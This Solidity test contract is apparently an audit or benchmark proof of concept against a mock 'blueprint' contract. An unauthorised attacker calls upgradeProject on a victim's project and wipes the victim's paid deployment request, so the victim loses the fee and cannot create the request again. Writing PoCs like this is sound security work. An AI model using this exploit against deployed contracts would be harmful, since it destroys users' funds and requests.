// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_579_L05_r1 is ExhibitHarness {
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupPayment();

        mockToken.mint(victim, 1000e18);
        uint256 initialVictimBalance = mockToken.balanceOf(victim);

        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("victim-project");
        string memory proposal = "proposal";
        string memory url = "https://example.com";

        vm.prank(victim);
        bytes32 reqId = blueprint.createAgentWithToken(
            pid, proposal, address(0), url, address(mockToken)
        );
        require(reqId != bytes32(0), "request not created");

        (, , bytes32[] memory beforeList) = blueprint.getProjectInfo(pid);
        assertEq(beforeList.length, 1, "deployment request missing before reset");

        vm.prank(attacker);
        blueprint.upgradeProject(pid);

        (, , bytes32[] memory afterList) = blueprint.getProjectInfo(pid);
        assertEq(afterList.length, 0, "project deployment request was not reset");

        assertEq(
            initialVictimBalance - mockToken.balanceOf(victim),
            100e18,
            "victim payment was not spent"
        );

        vm.expectRevert();
        vm.prank(victim);
        blueprint.createAgentWithToken(
            pid, proposal, address(0), url, address(mockToken)
        );
    }
}
